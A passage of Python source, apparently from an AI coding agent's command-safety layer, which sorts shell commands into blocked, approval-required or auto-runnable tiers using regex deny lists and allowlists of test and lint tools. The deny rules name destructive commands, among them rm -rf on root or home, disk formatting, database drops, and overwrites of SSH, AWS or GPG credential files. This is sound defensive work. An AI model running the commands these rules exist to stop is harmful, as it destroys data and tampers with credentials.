        "kinds": selected_kinds,
        "truncated": traversal_truncated,
    }


def impact_application_map(
    data: dict[str, Any],
    *,
    paths: list[str],
    symbols: list[str],
    depth: int,
    direction: str,
    edge_kinds: list[str] | None,
) -> dict[str, Any]:
    seeds = matching_node_ids(data, paths=paths, symbols=symbols)
    traversal = traverse_impact(
        data, seeds, depth=depth, direction=direction, edge_kinds=edge_kinds,
        limit=IMPACT_TRAVERSAL_LIMIT,
    )
    node_by_id, hops, reasons = traversal["nodes"], traversal["hops"], traversal["reasons"]
    selected_kinds, traversal_truncated = traversal["kinds"], traversal["truncated"]
    # Symbols defined in the queried files come last, so they never push the code
    # that depends on them out of the bounded list.
    own_symbols = {
        node_id for node_id in matching_node_ids(data, paths=paths, symbols=[])
        if node_by_id[node_id].get("kind") == "symbol"
    } - matching_node_ids(data, paths=[], symbols=symbols)
    ordered_ids = sorted(hops, key=lambda node_id: (node_id in own_symbols, hops[node_id], node_id))
    impacted_nodes = [
        {
            **node_by_id[node_id],
            "impact_hop": hops[node_id],
            "impact_reasons": reasons[node_id],
            "is_seed": node_id in seeds,
        }
        for node_id in ordered_ids
    ]
    used_edges = [data["edges"][index] for index in sorted(traversal["edge_indexes"])]
    normalized_paths = sorted({path.replace("\\", "/") for path in paths})
    return {
        "status": "ok",
        "schema_version": MAP_SCHEMA_VERSION,
        "query": {"paths": normalized_paths, "symbols": sorted(symbols)},
        "direction": direction,
        "depth": depth,
        "edge_kinds": sorted(selected_kinds),
        "seed_count": len(seeds),
        "seed_ids": sorted(seeds)[:MAP_QUERY_LIMIT],
        "seed_ids_truncated": len(seeds) > MAP_QUERY_LIMIT,
        "visited_node_count": len(impacted_nodes),
        "impacted_node_count": max(0, len(impacted_nodes) - len(seeds)),
        "depth_reached": max(hops.values(), default=0),
        "nodes": impacted_nodes[:MAP_QUERY_LIMIT],
        "nodes_truncated": len(impacted_nodes) > MAP_QUERY_LIMIT,
        "traversed_edge_count": len(used_edges),
        "edges": used_edges[:MAP_QUERY_LIMIT],
        "edges_truncated": len(used_edges) > MAP_QUERY_LIMIT,
        "traversal_truncated": traversal_truncated,
        "coverage_gap": not seeds,
    }


@functools.lru_cache(maxsize=4096)
def _path_pattern(pattern: str) -> re.Pattern[str]:
    # `**/` also stands for no folder at all: `**/*.ts` covers `App.ts`.
    marked = re.sub(r"(?<![^/])(?:\*\*/)+", "\0", pattern.replace("\\", "/"))
    return re.compile(fnmatch.translate(marked).replace("\0", "(?:.*/)?"))


def path_matches(path: str, pattern: str) -> bool:
    return _path_pattern(pattern).match(path.replace("\\", "/")) is not None


DISALLOWED_COMMAND_PATTERNS = [
    (
        re.compile(r"\brm\s+(-[a-zA-Z]*r[a-zA-Z]*f|-[a-zA-Z]*f[a-zA-Z]*r)\s+(/|~|\$HOME)", re.IGNORECASE),
        "Destructive file deletion (root or home directory)",
    ),
    (
        re.compile(r"\b(npm|yarn|pnpm|cargo|gem|pip|twine)\s+(publish|upload)\b", re.IGNORECASE),
        "Package repository publishing command",
    ),
    (
        re.compile(r"\bgit\s+(push\b|commit\b.*--amend\b)", re.IGNORECASE),
        "Remote repository mutation",
    ),
    (
        re.compile(r"\b(docker|podman)\s+push\b", re.IGNORECASE),
        "Container registry publishing",
    ),
    (
        re.compile(r"\b(eas\s+submit|fastlane\s+release|vercel\s+--prod|fly\s+deploy|netlify\s+deploy\s+--prod)\b", re.IGNORECASE),
        "Production deployment command",
    ),
    (
        re.compile(r"\b(mkfs|dd\s+if=|fdisk|format\s+[A-Z]:)\b", re.IGNORECASE),
        "Disk formatting / low-level block device write",
    ),
    (
        re.compile(r"\b(drop\s+(database|table|schema))\b", re.IGNORECASE),
        "Destructive database schema drop",
    ),
    (
        re.compile(r"(>\s*/etc/|>\s*~/\.(ssh|aws|gnupg)/)", re.IGNORECASE),
        "System configuration or security credential overwrite",
    ),
]

REQUIRES_APPROVAL_PATTERNS = [
    (
        re.compile(r"\b(curl|wget)\b", re.IGNORECASE),
        "Network download request",
    ),
    (
        re.compile(r"\bgit\s+(clone|pull|fetch)\b", re.IGNORECASE),
        "Remote Git network access",
    ),
    (
        re.compile(r"\b(prisma\s+migrate|alembic\s+upgrade|rails\s+db:migrate|sequelize\s+db:migrate)\b", re.IGNORECASE),
        "Database migration / schema modification",
    ),
    (
        re.compile(r"\b(kubectl|terraform|pulumi|helm)\s+(apply|destroy|up)\b", re.IGNORECASE),
        "Infrastructure resource mutation",
    ),
    (
        re.compile(r"\b(npm|yarn|pnpm)\s+(install|add)\b(?!\s+--frozen-lockfile)", re.IGNORECASE),
        "Package installation without frozen lockfile",
    ),
]

# "Safe" used to mean "a verification word appears somewhere in the segment", so
# `node deploy-test.js` or `./scripts/check-and-release.sh` were auto-runnable.
# A segment is now safe only when its executable is a recognised verification
# tool, or a package-manager script whose *name* is a verification name. The
# body of such a script is repository-defined; "safe" means "conventionally a
# check", not "proven harmless": a script that says otherwise in its name, or in
# its package.json text when the project is known, needs approval.
TEST_REASON = "Automated unit/integration test runner"
TYPECHECK_REASON = "Static typechecking verification"
LINT_REASON = "Static code linter / formatter audit"
ANALYZER_REASON = "Static security / analyzer inspection"
PACKAGE_SCRIPT_REASON = "Package script with a verification name (script body is repository-defined)"

SAFE_DIRECT_TOOLS = {
    "pytest": TEST_REASON,
    "jest": TEST_REASON,
    "vitest": TEST_REASON,
    "mocha": TEST_REASON,
    "unittest": TEST_REASON,
    "tsc": TYPECHECK_REASON,
    "mypy": TYPECHECK_REASON,
    "pyright": TYPECHECK_REASON,
    "eslint": LINT_REASON,
    "ruff": LINT_REASON,
    "flake8": LINT_REASON,
    "pylint": LINT_REASON,
    "swiftlint": LINT_REASON,
    "ktlint": LINT_REASON,
    "shellcheck": ANALYZER_REASON,
    "semgrep": ANALYZER_REASON,
    "bandit": ANALYZER_REASON,
}
CHECK_FLAG_TOOLS = {"black", "prettier", "isort", "swiftformat"}


class CheckerOptions(NamedTuple):
    flags: str  # one-letter options
    values: str  # one-letter options whose value may follow directly: `-n4`
    reads: frozenset[str]  # long options known to only read
    writes: frozenset[str]  # options known to change files or to run another program


def _plain_name(option: str) -> str:
    """`--output-file` and `--outputFile` -> `outputfile`: many tools accept both."""
    return option.replace("-", "").lower()


def _options(flags: str, values: str, reads: str, writes: str = "") -> CheckerOptions:
    return CheckerOptions(
        flags, values, frozenset(map(_plain_name, reads.split())),
        frozenset(name if len(name) == 1 else _plain_name(name) for name in writes.split()),
    )


_COMMON = "help version quiet verbose color no-color config "
_JS_TEST = _COMMON + (
    "bail ci silent coverage no-coverage reporter reporters test-name-pattern pass-with-no-tests max-workers "
    "test-timeout shard run changed "
)
# What the recognised checkers may be given without asking, and what is known to
# do more than check. An option on neither list needs approval, but does not count
# against a package script that uses it.
CHECKER_OPTIONS: dict[str, CheckerOptions] = {
    "pytest": _options("qvxlsh", "kmnrW", _COMMON + """
        exitfirst maxfail tb last-failed lf failed-first ff new-first nf stepwise sw stepwise-skip collect-only co
        durations durations-min no-header no-summary strict strict-markers strict-config disable-warnings showlocals
        no-showlocals capture show-capture log-level log-cli-level import-mode ignore ignore-glob deselect rootdir
        asyncio-mode cov cov-report cov-branch cov-fail-under no-cov no-cov-on-fail numprocesses maxprocesses dist
        timeout reruns reruns-delay randomly-seed only-rerun benchmark-skip benchmark-disable markers fixtures
        doctest-modules pyargs runxfail cache-show full-trace verbosity code-highlight xfail-tb p c""",
        "basetemp snapshot-update update-snapshots force-regen junitxml junit-xml log-file result-log inline-snapshot "
        "debug pastebin"),
    "unittest": _options("vqfbch", "kspt", "verbose quiet failfast buffer catch locals durations start-directory "
                         "pattern top-level-directory help"),
    "jest": _options("biwtceofh", "", _JS_TEST + """
        run-in-band test-path-pattern test-path-patterns find-related-tests only-changed only-failures changed-since
        changed-files-with-ancestor detect-open-handles force-exit colors no-colors json list-tests no-cache cache
        clear-mocks reset-mocks restore-mocks run-tests-by-path select-projects ignore-projects projects test-match
        test-regex test-path-ignore-patterns env root-dir roots randomize seed show-seed no-stack-trace expand
        error-on-deprecated log-heap-usage use-stderr last-commit debug show-config worker-idle-memory-limit
        max-concurrency open-handles-timeout collect-coverage collect-coverage-from coverage-reporters
        coverage-provider coverage-threshold watch-all watchman no-watchman""",
        "u update-snapshot output-file coverage-directory cache-directory clear-cache init"),
    "vitest": _options("tcrhv", "", _JS_TEST + """
        root dir environment globals pool threads no-threads isolate no-isolate file-parallelism no-file-parallelism
        min-workers hook-timeout retry project typecheck exclude mode hide-skipped-tests log-heap-usage allow-only
        dangerously-ignore-unhandled-errors watch no-watch sequence.seed sequence.shuffle coverage.enabled
        coverage.provider coverage.reporter coverage.include coverage.exclude expand-snapshot-diff no-typecheck""",
        "u update output-file coverage.reports-directory"),
    "mocha": _options("tgfiRrbupjscAShCV", "", _COMMON + """
        timeout grep fgrep invert reporter require recursive exit bail ui extension spec ignore exclude parallel jobs
        retries slow colors no-colors forbid-only forbid-pending check-leaks full-trace async-only sort package file
        delay dry-run no-timeout no-timeouts no-config no-package diff no-diff inline-diffs no-parallel no-exit
        pass-on-failing-test-suite fail-zero import"""),
    "tsc": _options("pvh", "", """
        help version project no-emit pretty skip-lib-check skip-default-lib-check strict no-implicit-any
        strict-null-checks no-unused-locals no-unused-parameters no-implicit-returns no-unchecked-indexed-access
        no-fallthrough-cases-in-switch exact-optional-property-types es-module-interop allow-js check-js jsx lib target
        module module-resolution types type-roots resolve-json-module isolated-modules list-files list-files-only
        explain-files trace-resolution diagnostics extended-diagnostics show-config no-error-truncation incremental
        no-incremental preserve-watch-output force-consistent-casing-in-file-names no-implicit-override composite""",
        "out-dir out-file out declaration-dir ts-build-info-file generate-trace generate-cpu-profile init clean"),
    "mypy": _options("vhV", "mpc", _COMMON + """
        config-file strict ignore-missing-imports follow-imports python-version platform exclude namespace-packages
        explicit-package-bases show-error-codes hide-error-codes show-error-context show-column-numbers pretty
        no-error-summary error-summary no-color-output color-output no-incremental incremental module package
        disallow-untyped-defs disallow-any-generics check-untyped-defs warn-unused-ignores warn-return-any
        warn-redundant-casts warn-unreachable no-implicit-optional strict-optional strict-equality
        disable-error-code enable-error-code no-site-packages show-traceback tb skip-version-check local-partial-types
        disallow-incomplete-defs disallow-untyped-calls warn-unused-configs no-warn-no-return""",
        "install-types python-executable junit-xml html-report txt-report xml-report xslt-html-report xslt-txt-report "
        "cobertura-xml-report any-exprs-report linecount-report linecoverage-report lineprecision-report"),
    "pyright": _options("pvh", "t", _COMMON + "project outputjson level stats warnings threads lib skipunannotated "
                        "dependencies pythonversion pythonplatform typeshedpath verifytypes ignoreexternal venvpath",
                        "createstub pythonpath"),
    "eslint": _options("cfhv", "", _COMMON + """
        ext max-warnings no-eslintrc no-config-lookup cache no-cache cache-strategy format ignore-path no-ignore
        ignore-pattern report-unused-disable-directives report-unused-disable-directives-severity
        report-unused-inline-configs no-inline-config rule env global parser parser-options no-error-on-unmatched-pattern
        no-warn-ignored warn-ignored pass-on-no-patterns pass-on-unpruned-suppressions stdin stdin-filename debug
        print-config inspect-config resolve-plugins-relative-to rulesdir plugin concurrency flag stats fix-type
        fix-dry-run exit-on-fatal-error""",
        "o fix output-file init suppress-all suppress-rule prune-suppressions cache-location cache-file"),
    "ruff": _options("qvsenh", "", _COMMON + """
        select ignore extend-select extend-ignore line-length target-version output-format no-fix no-fix-only diff check
        statistics show-files show-settings show-fixes preview no-preview exclude extend-exclude force-exclude
        no-force-exclude respect-gitignore no-respect-gitignore no-cache isolated silent exit-zero exit-non-zero-on-fix
        stdin-filename per-file-ignores no-unsafe-fixes range all""",
        "o fix fix-only unsafe-fixes add-noqa output-file"),
    "flake8": _options("qvhj", "", _COMMON + """
        max-line-length max-doc-length max-complexity select extend-select ignore extend-ignore count statistics
        show-source no-show-source exclude extend-exclude filename format hang-closing indent-size per-file-ignores
        append-config isolated jobs exit-zero benchmark doctests builtins stdin-display-name disable-noqa""",
        "output-file tee"),
    "pylint": _options("Eyvhx", "defrsj", _COMMON + """
        rcfile disable enable errors-only output-format reports score jobs ignore ignore-patterns ignore-paths
        max-line-length fail-under fail-on recursive load-plugins exit-zero msg-template py-version
        extension-pkg-allow-list good-names evaluation persistent ignored-modules ignored-classes""",
        "init-hook output generate-rcfile"),
    "swiftlint": _options("h", "", _COMMON + "strict lenient reporter path no-cache force-exclude enable-all-rules "
                          "only-rule progress use-script-input-files use-stdin silence-deprecation-warnings "
                          "in-process-sourcekit baseline compiler-log-path",
                          "fix autocorrect format output write-baseline"),
    "ktlint": _options("havV", "l", _COMMON + "reporter relative debug trace editorconfig limit log-level "
                       "patterns-from-stdin stdin code-style experimental disabled-rules android", "F format"),
    "shellcheck": _options("xaVh", "sSeifCPWo", _COMMON + "shell severity exclude include enable format external-sources "
                           "source-path check-sourced norc rcfile wiki-link-count list-optional"),
    "semgrep": _options("qvh", "flejc", _COMMON + """
        error strict json sarif text severity exclude include lang pattern metrics no-git-ignore timeout max-memory jobs
        baseline-commit test validate disable-version-check enable-version-check dryrun oss-only max-target-bytes
        exclude-rule timeout-threshold""", "a o autofix output"),
    "bandit": _options("rliqvhn", "cfxstbap", "recursive severity-level confidence-level format configfile baseline "
                       "exclude skip tests quiet verbose exit-zero ini profile msg-template help version number "
                       "aggregate ignore-nosec debug", "o output"),
    "black": _options("qvhSC", "ltW", _COMMON + "check diff line-length target-version include exclude extend-exclude "
                      "force-exclude preview fast safe workers skip-string-normalization skip-magic-trailing-comma pyi "
                      "stdin-filename required-version"),
    "prettier": _options("clhuv", "", _COMMON + """
        check list-different ignore-path log-level loglevel plugin no-config no-editorconfig cache ignore-unknown
        with-node-modules parser no-error-on-unmatched-pattern config-precedence tab-width print-width single-quote
        trailing-comma no-semi use-tabs prose-wrap end-of-line""", "w write"),
    "isort": _options("cqvh", "lp", _COMMON + "check check-only diff profile line-length settings-path sp settings-file "
                      "skip skip-glob extend-skip extend-skip-glob gitignore skip-gitignore src src-path project "
                      "filter-files show-files stdin jobs", "overwrite-in-place i w in-place write"),
    "swiftformat": _options("h", "", _COMMON + "lint dryrun strict lenient rules disable enable exclude swift-version "
                            "reporter base-config no-cache unexclude", "i w in-place write report"),
    "cargo": _options("prqvh", "Fj", "all workspace package lib bins bin tests test examples example all-targets "
                      "all-features features no-default-features release locked offline frozen quiet verbose no-run "
                      "no-fail-fast doc message-format color jobs keep-going profile exclude benches bench manifest-path "
                      "check no-deps help target ignore-rust-version", "fix config emit"),
    "go": _options("vhnx", "p", "run race short count timeout cover covermode coverpkg cpu parallel failfast json tags "
                   "bench benchtime benchmem list shuffle skip vet mod trimpath fullpath",
                   "exec toolexec vettool overlay ldflags"),
    "swift": _options("vqlch", "", "filter skip parallel no-parallel enable-code-coverage configuration package-path "
                      "verbose quiet num-workers list-tests skip-build help very-verbose", "xunit-output"),
    "flutter": _options("vh", "txjr", """
        help verbose version color no-color suppress-analytics no-version-check name plain-name tags exclude-tags
        coverage no-coverage branch-coverage coverage-package merge-coverage no-merge-coverage concurrency reporter
        timeout ignore-timeouts no-ignore-timeouts run-skipped no-run-skipped fail-fast no-fail-fast
        test-randomize-ordering-seed total-shards shard-index test-assets no-test-assets pub no-pub flavor dart-define
        track-widget-creation no-track-widget-creation fatal-infos no-fatal-infos fatal-warnings no-fatal-warnings
        current-package no-current-package congratulate no-congratulate preamble no-preamble watch no-watch""",
        "update-goldens write coverage-path file-reporter"),
    "dart": _options("vh", "nNtxpcPjr", """
        help verbose version color no-color suppress-analytics name plain-name tags exclude-tags platform compiler preset
        concurrency reporter timeout ignore-timeouts run-skipped no-run-skipped fail-fast no-retry
        test-randomize-ordering-seed total-shards shard-index chain-stack-traces no-chain-stack-traces
        fatal-infos fatal-warnings no-fatal-warnings format enable-experiment""", "coverage file-reporter"),
    "bun": _options("t", "", "test-name-pattern timeout bail coverage only todo rerun-each coverage-reporter seed randomize",
                    "u update-snapshots coverage-dir reporter-outfile"),
    "gradle": _options("sSidqwxah", "P", "info debug quiet warn stacktrace full-stacktrace console daemon no-daemon "
                       "parallel no-parallel max-workers continue offline build-cache no-build-cache configuration-cache "
                       "no-configuration-cache rerun-tasks tests exclude-task configure-on-demand warning-mode dry-run "
                       "profile help version", "I init-script"),
    "make": _options("kjsnihwOBC", "j", "jobs keep-going silent quiet dry-run no-print-directory print-directory "
                     "output-sync always-make directory help"),
    "xcodebuild": _options("", "", "scheme workspace project destination configuration sdk quiet verbose only-testing "
                           "skip-testing test-plan enable-code-coverage parallel-testing-enabled target arch json list "
                           "maximum-parallel-testing-workers parallel-testing-worker-count retry-tests-on-failure "
                           "test-iterations run-tests-until-failure test-timeouts-enabled show-build-timing-summary "
                           "hide-shell-script-environment destination-timeout only-test-configuration"),
}
SINGLE_DASH_TOOLS = {"tsc", "go", "xcodebuild"}  # `-noEmit`, `-run`, `-scheme`
# Allowed options that do more than check with some values: options inside a value
# (`pytest -o addopts=...`), a file to write, or a check that is switched off.
RISKY_VALUES: dict[tuple[str, str], str] = {
    ("pytest", "p"): r"^(?!no:)", ("pytest", "o"): "addopts", ("pytest", "overrideini"): "addopts",
    ("pytest", "covreport"): ":",
    ("jest", "config"): r"^\s*\{", ("jest", "c"): r"^\s*\{", ("jest", "watchall"): "^(?!false)",
    ("ruff", "config"): "=",
    ("pylint", "outputformat"): ":", ("pylint", "f"): ":", ("ktlint", "reporter"): "output=",
    ("tsc", "noemit"): "(?i)^false$", ("go", "mod"): "^mod$",
}
RUNNING_OPTIONS = {"exec", "toolexec", "vettool", "initscript", "I", "inithook", "pythonexecutable", "pythonpath", "config",
                   "overlay", "ldflags"}
ACTING_SUBCOMMANDS = {
    "ruff": {"clean", "server"}, "vitest": {"init"}, "mocha": {"init"},
    "swiftlint": {"fix", "autocorrect", "baseline", "docs", "generatedocs"},
    "semgrep": {"ci", "login", "logout", "publish", "installsemgreppro", "lsp", "mcp"},
    "ktlint": {"installgitprecommithook", "installgitprepushhook", "generateeditorconfig", "applytoidea",
               "applytoideaproject"},
}
READING_SUBCOMMANDS = {"run", "check", "format", "scan", "lint", "analyze", "related", "list"}
ARGUMENT_FILE_TOOLS = {"tsc", "mypy", "pytest"}  # `mypy @file` takes its options from the file
RUNNER_OPTIONS = {"--no-install", "--no", "--offline", "--prefer-offline", "--quiet", "-q", "--silent", "--"}
NPM_OPTIONS_ELSEWHERE = ("scriptshell", "shell", "prefix", "userconfig", "globalconfig", "nodeoptions")
# Variables that change how a check talks, not what it runs or where it writes. Tools
# read far more of them than could be listed as bad (`JAVA_HOME`, `CC`, `RUFF_OUTPUT_FILE`).
HARMLESS_VARIABLES = re.compile(
    r"^(CI|NODE_ENV|BABEL_ENV|DEBUG|NO_COLOR|FORCE_COLOR|CLICOLOR(_FORCE)?|NODE_DISABLE_COLORS|COLORTERM|TERM|COLUMNS"
    r"|LINES|TZ|LANG|LANGUAGE|LC_[A-Z]+|DO_NOT_TRACK|HUSKY|NODE_NO_WARNINGS|ESLINT_USE_FLAT_CONFIG|EXPO_PUBLIC_\w+"
    r"|EXPO_(NO_TELEMETRY|OFFLINE)|PYTHON(DONTWRITEBYTECODE|UNBUFFERED|HASHSEED|UTF8|IOENCODING|FAULTHANDLER|DEVMODE"
    r"|NOUSERSITE)|PYTEST_DISABLE_PLUGIN_AUTOLOAD|RUST_(BACKTRACE|LOG)|CARGO_(TERM_COLOR|INCREMENTAL)|GOMAXPROCS)$"
)
# These carry options or a folder, so the value has to be known as well.
HARMLESS_VALUES = {
    "NODE_OPTIONS": re.compile(
        r"(\s*--(max[-_](old|semi)[-_]space[-_]size|stack[-_]size|stack-trace-limit|unhandled-rejections)[= ][\w-]+"
        r"|\s*--(experimental-vm-modules|experimental-strip-types|no-warnings|no-deprecation|trace-warnings"
        r"|trace-deprecation|trace-uncaught|enable-source-maps|openssl-legacy-provider|expose-gc)(?=\s|$))*\s*"
    ),
    "RUSTFLAGS": re.compile(r"(\s*-[ADFW]\s*[\w:-]+|\s*--cfg[= ][\w=]+)*\s*"),
    "PYTHONPATH": re.compile(r"(?!/|.*\.\.)[\w./-]*"),  # a folder of the project
}
PACKAGE_MANAGERS = ("npm", "yarn", "pnpm", "bun")
VERIFICATION_SCRIPT_NAME = re.compile(
    r"^(test|tests|lint|typecheck|type-check|types|check|tsc|verify|validate)([:._-][\w:.-]*)?$",
    re.IGNORECASE,
)
# Namespaced scripts such as `i18n:check` or `rules:test`. "audit" is not on the
# list: real projects use it both for read-only checks and for report writers
# (`*:audit` scripts that rewrite reports/), so an audit script must be vouched
# for in `commands.trusted`.
VERIFICATION_SCRIPT_PARTS = {
    "test", "tests", "lint", "typecheck", "type-check", "types", "check", "verify",
    "validate",
}
# A check whose name also says it changes something is not a check: `lint:fix`,
# `test-and-deploy`, `verify:publish`, Gradle's `lintFix`.
MUTATING_WORDS = {
    "fix", "fixes", "autofix", "write", "rewrite", "deploy", "deployment", "release", "publish", "submit",
    "upload", "push", "ship", "promote", "rollout", "migrate",
}
# These also name things that are only checked (`test:update-check`), so they count
# only as a subcommand of their own inside a script: `prisma generate`.
MUTATING_SUBCOMMANDS = {
    "update", "upgrade", "format", "generate", "codegen", "sync", "commit", "tag", "bump", "seed", "reset",
    "clean", "delete", "remove", "drop", "destroy", "purge", "install", "prebuild",
}
# Programs whose purpose is to change files, stores or servers.
MUTATING_PROGRAMS = {
    "rm", "rmdir", "mv", "cp", "dd", "tee", "truncate", "rimraf", "del-cli", "shx", "eas", "fastlane", "vercel",
    "netlify", "firebase", "wrangler", "flyctl", "fly", "heroku", "gh", "aws", "gcloud", "az", "ssh", "scp",
    "rsync", "np", "semantic-release", "release-it", "changeset", "lerna", "gh-pages", "surge",
    "standard-version", "eas-cli", "firebase-tools", "netlify-cli", "@changesets/cli", "unlink", "ln", "chmod",
    "chown", "sudo", "dropdb", "cpy", "cpx", "copyfiles", "del", "erase", "rd", "move", "copy", "xcopy", "robocopy",
}
MUTATING_ARGUMENTS = (
    "--fix", "--fix-only", "--unsafe-fixes", "--write", "--autofix", "--autocorrect", "--in-place",
    "--apply", "--apply-unsafe", "--update", "--update-snapshots", "--updateSnapshot", "-u",
)
# Programs whose `-u` is not "update snapshots": `mocha -u bdd`, `sort -u`, `prettier -u`.
OTHER_MEANING_OF_U = {"mocha", "prettier", "sort", "diff", "python", "python3"}
# The same for what is handed to a script whose tool is not known, in any spelling.
SCRIPT_OPTIONS_THAT_WRITE = {_plain_name(name) for name in MUTATING_ARGUMENTS if name != "-u"} | {
    "snapshotupdate", "basetemp", "installtypes", "outputfile", "coveragedirectory", "coverage.reportsdirectory",
    "junitxml", "addnoqa", "suppressall",
}
MUTATING_REASON = "Script that by its name or content changes files, publishes or deploys"
SCRIPT_RUNNERS = {"npm-run-all", "npm-run-all2", "run-s", "run-p"}
SHELLS = {"sh", "bash", "zsh", "dash", "ksh"}
SHELL_WORDS = {
    "{", "}", "(", ")", "!", "if", "then", "elif", "else", "fi", "while", "until", "do", "done", "esac",
}
# Programs that only start another one, with their options that take a value.
WRAPPERS: dict[str, tuple[str, ...]] = {
    "npx": ("--workspace", "-w", "--package", "-p"), "bunx": (), "pnpx": (), "cross-env": (), "cross-env-shell": (),
    "dotenv": ("-e", "-v", "-p"), "env-cmd": ("-f", "-e", "-r"), "env": ("-u", "--unset", "-C", "--chdir"),
    "time": (), "nice": ("-n",), "nohup": (), "timeout": ("-s", "--signal", "-k", "--kill-after"),
    "exec": (), "command": (), "caffeinate": ("-t", "-w"),
}
# Test runners that are not auto-runnable by themselves, but whose arguments are
# only test and configuration names: `detox test -c ios.release`.
TEST_SUBCOMMANDS = {("detox", "test"), ("playwright", "test"), ("cypress", "run")}
VERIFICATION_TASK_NAME = re.compile(r"^(test|lint|check|detekt)\w*$", re.IGNORECASE)
# Gradle checks of the release build variant; `checkAndRelease` is not one.
GRADLE_RELEASE_CHECK = re.compile(r"^(test\w*ReleaseUnitTest|lint(Vital)?Release)$")
# Matched against parsed tokens, so a quoted value may hold spaces: `NODE_OPTIONS='--a --b' jest`.
ENV_ASSIGNMENT = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")


def _has_mutating_word(text: str) -> bool:
    spaced = re.sub(r"[^a-z0-9]+", " ", re.sub(r"([a-z0-9])([A-Z])", r"\1 \2", text).lower())
    spaced = re.sub(r"\bpush (notifications?|tokens?|messages?)\b", " ", spaced)  # a feature, not `git push`
    # What is checked, not what is done: `check-release-notes.js`.
    spaced = re.sub(
        r"\b(check|verify|validate|lint|test) (release|ship|deploy) (notes?|dates?|versions?|config)\b", " ", spaced
    )
    return any(word in MUTATING_WORDS for word in spaced.split())


def _segment_tokens(segment: str) -> list[str] | None:
    try:
        tokens = shlex.split(segment)
    except ValueError:
        return None
    while tokens and ENV_ASSIGNMENT.match(tokens[0]):
        tokens.pop(0)
    return tokens or None


def _package_script_name(manager: str, args: list[str]) -> str | None:
    """Return the package.json script a package-manager invocation runs, if any."""
    if not args:
        return None
    sub = args[0]
    if manager == "npm":
        if sub in ("test", "t", "tst"):
            return "test"
        if sub in ("run", "run-script") and len(args) > 1:
            return args[1]
        return None
    if manager == "bun":
        return args[1] if sub == "run" and len(args) > 1 else None
    # yarn / pnpm run scripts both as `<pm> run <name>` and `<pm> <name>`.
    if sub == "run":
        return args[1] if len(args) > 1 else None
    if sub.startswith("-") or sub in PACKAGE_MANAGER_BUILTINS:
        return None
    return sub


PACKAGE_MANAGER_BUILTINS = {
    "install", "i", "add", "remove", "rm", "up", "upgrade", "update", "exec", "dlx",
    "why", "info", "workspace", "workspaces", "audit", "cache", "config", "init",
    "link", "unlink", "pack", "publish", "set", "version", "node", "bin", "global",
    "outdated", "prune", "rebuild", "store", "env", "create", "import", "patch",
}


def _package_script_call(segment: str) -> tuple[str, list[str]] | None:
    """(script name, its extra arguments) when a segment runs a package.json script."""
    tokens = _segment_tokens(segment)
    if not tokens:
        return None
    manager = Path(tokens[0]).name.lower()
    if manager not in PACKAGE_MANAGERS:
        return None
    name = _package_script_name(manager, tokens[1:])
    if not name:
        return None
    used = 1 if manager == "npm" and name == "test" and tokens[1] not in ("run", "run-script") else (
        2 if tokens[1] in ("run", "run-script") else 1)
    return name, [argument for argument in tokens[1 + used:] if argument != "--"]


MUTATING_VERDICT = {"tier": "requires-approval", "reasons": [MUTATING_REASON]}


def _changes_by_argument(args: list[str]) -> bool:
    """Whether what is handed to a package script makes its tool write."""
    return _has_option(args, *MUTATING_ARGUMENTS) or any(
        name in SCRIPT_OPTIONS_THAT_WRITE for name, _ in _given_options("", args)
    )


def _script_verdict(name: str, args: list[str], scripts: dict[str, str], seen: set[str]) -> dict[str, Any] | None:
    """What a package script does beyond checking, or None when nothing was found.

    A script named like a check is only "conventionally a check". This reads the
    script, the `pre`/`post` scripts that run with it and the scripts it calls,
    and reports whether any of them needs approval. A command that is merely
    unknown (`node scripts/check-links.js`) does not count against the name.

    `seen` is shared by the whole search: every script is read once, and what is
    found in it reaches the first caller, so calling it again adds nothing.
    """
    if _has_mutating_word(name) or _changes_by_argument(args):
        return MUTATING_VERDICT
    parts = [part for part in (f"pre{name}", name, f"post{name}") if part in scripts]
    # A name that is not read here, such as a script of another package, is not marked as read.
    if name in seen or not parts:
        return None
    seen.add(name)
    for part in parts:
        # A package manager appends the arguments to the script, so its tool gets these options.
        options = [arg for arg in args if arg.startswith("-") and arg != "--"] if part == name else []
        reasons = _shell_text_reasons(" ".join([scripts[part], shlex.join(options)]).strip(), scripts, seen)
        if reasons:
            return {
                "tier": "requires-approval",
                "reasons": list(dict.fromkeys(
                    reason if ", in script `" in reason else f"{reason}, in script `{part}`" for reason in reasons
                )),
            }
    return None


def _package_call_verdict(segment: str, scripts: dict[str, str]) -> dict[str, Any] | None:
    call = _package_script_call(segment)
    try:
        return _script_verdict(call[0], call[1], scripts, set()) if call else None
    except RecursionError:
        return {"tier": "requires-approval", "reasons": ["Package scripts nested too deeply to read"]}


def _shell_text_reasons(text: str, scripts: dict[str, str], seen: set[str]) -> list[str]:
    """Reasons for approval in shell text: a script's body, or `sh -c` text."""
    # Silencing output changes nothing: `tsc --noEmit > /dev/null 2>&1`.
    segments, doubt = _scan_shell(re.sub(r"\d?>\s*/dev/null(?![^\s;&|)])|\d>&\d", " ", text))
    reasons = [doubt] if doubt else []
    for segment in segments:
        verdict = _pattern_verdict(segment) or _program_verdict(_segment_tokens(segment) or [], scripts, seen)
        reasons.extend(verdict["reasons"] if verdict else [])
        # Other variables and braces are ordinary in a script; these are only there to make an option.
        plain = _unquoted(segment)
        if re.search(r"\$IFS", plain) or BRACE_OPTION.search(plain) or BRACE_BEFORE_OPTION.search(plain):
            reasons.append("Expansion that can add options")
    return reasons


def _skip_options(args: list[str], with_value: tuple[str, ...] = ()) -> list[str]:
    index = 0
    while index < len(args) and args[index].startswith("-"):
        index += 2 if args[index] in with_value else 1
    return args[index:]


def _started_program(tokens: list[str]) -> list[str]:
    """Drop shell grouping, keywords, assignments and wrappers in front of a program."""
    tokens = list(tokens)
    if tokens and tokens[-1].count(")") > tokens[-1].count("("):
        tokens[-1] = tokens[-1].rstrip(")")
    while tokens:
        head = tokens[0]
        name = _program_name(head)
        if head in SHELL_WORDS or head.endswith("()") or not head or ENV_ASSIGNMENT.match(head):
            tokens = tokens[1:]
        elif head.startswith("("):
            tokens[0] = head.lstrip("(")
        elif name in WRAPPERS:
            tokens = _skip_options(tokens[1:], WRAPPERS[name])
            if name == "timeout":
                tokens = tokens[1:]
        else:
            break
    return tokens


def _program_name(token: str) -> str:
    """`node_modules/.bin/rimraf`, `rimraf@5` -> `rimraf`."""
    name = Path(token).name.lower()
    return name.split("@", 1)[0] or name


def _program_verdict(tokens: list[str], scripts: dict[str, str], seen: set[str]) -> dict[str, Any] | None:
    """Whether a command inside a package script is known to change something."""
